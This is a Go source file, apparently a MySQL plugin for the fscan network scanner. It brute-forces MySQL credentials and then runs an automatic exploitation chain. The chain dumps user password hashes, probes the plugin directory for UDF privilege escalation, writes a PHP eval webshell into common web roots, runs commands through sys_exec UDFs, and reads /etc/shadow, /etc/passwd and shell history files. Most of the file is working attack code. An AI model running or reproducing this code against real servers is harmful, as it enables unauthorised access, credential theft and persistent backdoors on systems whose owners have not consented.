package Plugins

import (
	"database/sql"
	"fmt"
	_ "github.com/go-sql-driver/mysql"
	"github.com/shadow1ng/fscan/common"
	"strings"
	"time"
)

// MySQLExploitConfig MySQL利用配置
type MySQLExploitConfig struct {
	EnableSQLExec      bool
	EnablePrivEsc      bool
	EnableCmdExec      bool
	TestSQLQueries     []string
	CustomSQLQuery     string
	UDFDLLPath         string
	IntoOutfileDir     string
}

var mysqlConfig = MySQLExploitConfig{
	EnableSQLExec:  true,
	EnablePrivEsc:  true,
	EnableCmdExec:  true,
	TestSQLQueries: []string{
		"SELECT VERSION()",
		"SELECT USER()",
		"SELECT DATABASE()",
		"SHOW DATABASES",
		"SELECT concat(user,':',host,':',password) FROM mysql.user",
	},
	IntoOutfileDir: "/var/lib/mysql/files/",
}

func MysqlScan(info *common.HostInfo) (tmperr error) {
	if common.IsBrute {
		return
	}
	starttime := time.Now().Unix()
	for _, user := range common.Userdict["mysql"] {
		for _, pass := range common.Passwords {
			pass = strings.Replace(pass, "{user}", user, -1)
			flag, err := MysqlConn(info, user, pass)
			if flag == true && err == nil {
				return err
			} else {
				errlog := fmt.Sprintf("[-] mysql %v:%v %v %v %v", info.Host, info.Ports, user, pass, err)
				common.LogError(errlog)
				tmperr = err
				if common.CheckErrs(err) {
					return err
				}
				if time.Now().Unix()-starttime > (int64(len(common.Userdict["mysql"])*len(common.Passwords)) * common.Timeout) {
					return err
				}
			}
		}
	}
	return tmperr
}

func MysqlConn(info *common.HostInfo, user string, pass string) (flag bool, err error) {
	flag = false
	Host, Port, Username, Password := info.Host, info.Ports, user, pass
	dataSourceName := fmt.Sprintf("%v:%v@tcp(%v:%v)/mysql?charset=utf8&timeout=%v", Username, Password, Host, Port, time.Duration(common.Timeout)*time.Second)
	db, err := sql.Open("mysql", dataSourceName)
	if err == nil {
		db.SetConnMaxLifetime(time.Duration(common.Timeout) * time.Second)
		db.SetConnMaxIdleTime(time.Duration(common.Timeout) * time.Second)
		db.SetMaxIdleConns(0)
		defer db.Close()
		err = db.Ping()
		if err == nil {
			result := fmt.Sprintf("[+] mysql %v:%v:%v %v", Host, Port, Username, Password)
			common.LogSuccess(result)
			flag = true

			// 保存凭证到全局变量
			common.SaveCred("mysql", Host, Port, Username, Password)

			// 如果没有指定利用参数，执行默认利用模块
			if !common.SQLExec && !common.PrivilegeEsc && !common.ShellExec {
				MysqlExploit(db, info, Username, Password)
			}
		}
	}
	return flag, err
}

// MysqlExploit MySQL爆破成功后的利用模块
func MysqlExploit(db *sql.DB, info *common.HostInfo, user, pass string) {
	common.LogSuccess(fmt.Sprintf("[*] MySQL exploit started for %s@%s", user, info.Host))

	// 1. 信息收集
	MysqlInfoGather(db)

	// 2. 权限检查
	privileges := MysqlCheckPrivileges(db)
	common.LogSuccess(fmt.Sprintf("[*] MySQL privileges: %s", privileges))

	// 3. SQL执行测试
	if mysqlConfig.EnableSQLExec {
		MysqlExecuteQueries(db)
	}

	// 4. 提权尝试
	if mysqlConfig.EnablePrivEsc {
		MysqlPrivilegeEscalation(db, info, user, pass)
	}

	// 5. 命令执行尝试
	if mysqlConfig.EnableCmdExec {
		MysqlCommandExecution(db)
	}

	common.LogSuccess(fmt.Sprintf("[*] MySQL exploit completed for %s@%s", user, info.Host))
}

// MysqlInfoGather 信息收集
func MysqlInfoGather(db *sql.DB) {
	queries := map[string]string{
		"Version":    "SELECT VERSION()",
		"User":       "SELECT USER()",
		"Database":   "SELECT DATABASE()",
		"DataDir":    "SHOW VARIABLES LIKE 'datadir'",
		"PluginDir":  "SHOW VARIABLES LIKE 'plugin_dir'",
		"Socket":     "SHOW VARIABLES LIKE 'socket'",
		"Port":       "SHOW VARIABLES LIKE 'port'",
		"Basedir":    "SHOW VARIABLES LIKE 'basedir'",
		"Hosts":      "SELECT host FROM mysql.user GROUP BY host",
	}

	common.LogSuccess("[*] MySQL Information Gathering:")
	for name, query := range queries {
		if rows, err := db.Query(query); err == nil {
			var result string
			for rows.Next() {
				if len(query) > 20 {
					// 处理SHOW VARIABLES等返回两列的情况
					var key, value string
					rows.Scan(&key, &value)
					result = fmt.Sprintf("%s: %s", key, value)
				} else {
					rows.Scan(&result)
				}
				common.LogSuccess(fmt.Sprintf("    [%s] %s", name, result))
			}
			rows.Close()
		}
	}

	// 列出所有数据库
	if rows, err := db.Query("SHOW DATABASES"); err == nil {
		common.LogSuccess("    [Databases]")
		for rows.Next() {
			var dbName string
			rows.Scan(&dbName)
			common.LogSuccess(fmt.Sprintf("        - %s", dbName))
		}
		rows.Close()
	}
}

// MysqlCheckPrivileges 检查当前用户权限
func MysqlCheckPrivileges(db *sql.DB) string {
	var privileges []string

	// 检查FILE权限（读写文件）
	if rows, err := db.Query("SHOW GRANTS"); err == nil {
		for rows.Next() {
			var grant string
			rows.Scan(&grant)
			if strings.Contains(grant, "FILE") || strings.Contains(grant, "ALL") || strings.Contains(grant, "SUPER") {
				privileges = append(privileges, "FILE")
			}
			if strings.Contains(grant, "ALL PRIVILEGES") {
				privileges = append(privileges, "ALL")
			}
		}
		rows.Close()
	}

	// 检查是否为root用户
	var currentUser string
	db.QueryRow("SELECT USER()").Scan(&currentUser)
	if strings.HasPrefix(currentUser, "root@") {
		privileges = append(privileges, "ROOT")
	}

	if len(privileges) == 0 {
		return "LIMITED"
	}
	return strings.Join(privileges, ", ")
}

// MysqlExecuteQueries 执行SQL查询测试
func MysqlExecuteQueries(db *sql.DB) {
	common.LogSuccess("[*] MySQL SQL Execution:")

	// 尝试读取用户凭证
	query := "SELECT host, user, authentication_string, plugin FROM mysql.user"
	if rows, err := db.Query(query); err == nil {
		common.LogSuccess("    [User Credentials from mysql.user]")
		for rows.Next() {
			var host, username, authStr, plugin string
			rows.Scan(&host, &username, &authStr, &plugin)
			if authStr != "" {
				common.LogSuccess(fmt.Sprintf("        %s@%s | Plugin: %s | Hash: %s", username, host, plugin, authStr[:20]+"..."))
			}
		}
		rows.Close()
	}

	// 列出所有表
	if rows, err := db.Query("SHOW TABLES"); err == nil {
		var tables []string
		for rows.Next() {
			var table string
			rows.Scan(&table)
			tables = append(tables, table)
		}
		rows.Close()
		if len(tables) > 0 {
			common.LogSuccess(fmt.Sprintf("    [Current Database Tables] Total: %d", len(tables)))
			for _, t := range tables {
				common.LogSuccess(fmt.Sprintf("        - %s", t))
			}
		}
	}
}

// MysqlPrivilegeEscalation MySQL提权
func MysqlPrivilegeEscalation(db *sql.DB, info *common.HostInfo, user, pass string) {
	common.LogSuccess("[*] MySQL Privilege Escalation:")

	// 1. UDF提权
	MysqlUDFExploit(db, info)

	// 2. MOOF提权 (CVE-2016-6663, CVE-2016-6664)
	MysqlMOOFExploit(db)

	// 3. 启动项提权
	MysqlStartupExploit(db, info)
}

// MysqlUDFExploit UDF提权
func MysqlUDFExploit(db *sql.DB, info *common.HostInfo) {
	common.LogSuccess("    [UDF Exploit]")

	// 检查plugin_dir和是否有FILE权限
	var pluginDir string
	db.QueryRow("SHOW VARIABLES LIKE 'plugin_dir'").Scan(new(string), &pluginDir)

	if pluginDir != "" {
		common.LogSuccess(fmt.Sprintf("        Plugin directory: %s", pluginDir))

		// 检查是否可以写入plugin目录
		checkQuery := fmt.Sprintf("SELECT 'test' INTO DUMPFILE '%s/test.txt'", pluginDir)
		if _, err := db.Exec(checkQuery); err == nil {
			common.LogSuccess("        [+] Can write to plugin directory!")

			// 创建UDF库的十六进制编码（简单的sys_exec UDF）
			// 实际使用时需要真实的UDF DLL/Lib的hex编码
			common.LogSuccess("        [*] UDF injection is possible - manual exploitation required")
			common.LogSuccess("        [*] Suggested payload: SELECT ... INTO DUMPFILE '" + pluginDir + "/lib_mysqludf_sys.so'")
		} else {
			common.LogSuccess(fmt.Sprintf("        [-] Cannot write to plugin directory: %v", err))
		}
	}
}

// MysqlMOOFExploit MySQL Overflow Of File提权
func MysqlMOOFExploit(db *sql.DB) {
	common.LogSuccess("    [MOOF Exploit (CVE-2016-6663/6664)]")

	// 检查表权限
	var dbPath string
	db.QueryRow("SHOW VARIABLES LIKE 'datadir'").Scan(new(string), &dbPath)

	common.LogSuccess(fmt.Sprintf("        Data directory: %s", dbPath))
	common.LogSuccess("        [*] MOOF exploitation requires table creation privileges and specific MySQL version")

	// 检查MySQL版本
	var version string
	db.QueryRow("SELECT VERSION()").Scan(&version)
	common.LogSuccess(fmt.Sprintf("        MySQL Version: %s", version))
}

// MysqlStartupExploit 启动项提权
func MysqlStartupExploit(db *sql.DB, info *common.HostInfo) {
	common.LogSuccess("    [Startup File Exploit]")

	// Windows: C:\\ProgramData\\MySQL\\MySQL Server X.X\\my.ini
	// Linux: /etc/mysql/my.cnf, ~/.my.cnf

	// 检查系统类型
	var version string
	db.QueryRow("SELECT VERSION()").Scan(&version)

	if strings.Contains(version, "MariaDB") || strings.Contains(version, "MySQL") {
		common.LogSuccess("        [*] Startup file exploitation possible")
		common.LogSuccess("        [*] Location: /etc/my.cnf or ~/.my.cnf on Linux")
		common.LogSuccess("        [*] Location: C:\\\\ProgramData\\\\MySQL\\\\my.ini on Windows")
	}
}

// MysqlCommandExecution MySQL命令执行
func MysqlCommandExecution(db *sql.DB) {
	common.LogSuccess("[*] MySQL Command Execution:")

	// 1. INTO OUTFILE 写webshell
	MysqlIntoOutfileWebshell(db)

	// 2. 如果已安装UDF，尝试命令执行
	MysqlUDFCommandExec(db)

	// 3. 读取敏感文件
	MysqlReadSensitiveFiles(db)
}

// MysqlIntoOutfileWebshell 使用INTO OUTFILE写webshell
func MysqlIntoOutfileWebshell(db *sql.DB) {
	common.LogSuccess("    [INTO OUTFILE Webshell]")

	// 常见的web目录
	webDirs := []string{
		"/var/www/html/",
		"/var/www/",
		"/usr/share/nginx/html/",
		"/home/wwwroot/",
		"C:/inetpub/wwwroot/",
		"C:/xampp/htdocs/",
	}

	// PHP webshell payload
	webshell := "<?php @eval($_POST['cmd']); ?>"
	webshellQuery := fmt.Sprintf("SELECT '%s' INTO DUMPFILE '%s/shell.php'", webshell, "%s")

	for _, dir := range webDirs {
		query := fmt.Sprintf(webshellQuery, dir)
		if _, err := db.Exec(query); err == nil {
			common.LogSuccess(fmt.Sprintf("        [+] Webshell written to: %sshell.php", dir))
		}
	}
}

// MysqlUDFCommandExec 使用UDF执行命令
func MysqlUDFCommandExec(db *sql.DB) {
	common.LogSuccess("    [UDF Command Execution]")

	// 检查sys_exec是否存在
	if rows, err := db.Query("SELECT * FROM mysql.func WHERE name='sys_exec'"); err == nil {
		if rows.Next() {
			common.LogSuccess("        [+] sys_exec UDF found!")
			// 执行测试命令
			testCmd := "SELECT sys_exec('whoami')"
			if _, err := db.Exec(testCmd); err == nil {
				common.LogSuccess("        [+] Command executed via UDF!")
			}
		}
		rows.Close()
	}

	// 检查sys_eval
	if rows, err := db.Query("SELECT * FROM mysql.func WHERE name='sys_eval'"); err == nil {
		if rows.Next() {
			common.LogSuccess("        [+] sys_eval UDF found!")
		}
		rows.Close()
	}
}

// MysqlReadSensitiveFiles 读取敏感文件
func MysqlReadSensitiveFiles(db *sql.DB) {
	common.LogSuccess("    [Sensitive Files Reading]")

	sensitiveFiles := []string{
		"/etc/passwd",
		"/etc/shadow",
		"C:\\Windows\\System32\\drivers\\etc\\hosts",
		"C:\\Windows\\win.ini",
		"/etc/mysql/my.cnf",
		"~/.mysql_history",
		"~/.bash_history",
	}

	for _, file := range sensitiveFiles {
		query := fmt.Sprintf("SELECT LOAD_FILE('%s')", file)
		var content string
		if err := db.QueryRow(query).Scan(&content); err == nil && content != "" {
			common.LogSuccess(fmt.Sprintf("        [+] Successfully read: %s", file))
			// 只显示前200字符
			if len(content) > 200 {
				common.LogSuccess(fmt.Sprintf("            Content preview: %s...", content[:200]))
			} else {
				common.LogSuccess(fmt.Sprintf("            Content: %s", content))
			}
		}
	}
}
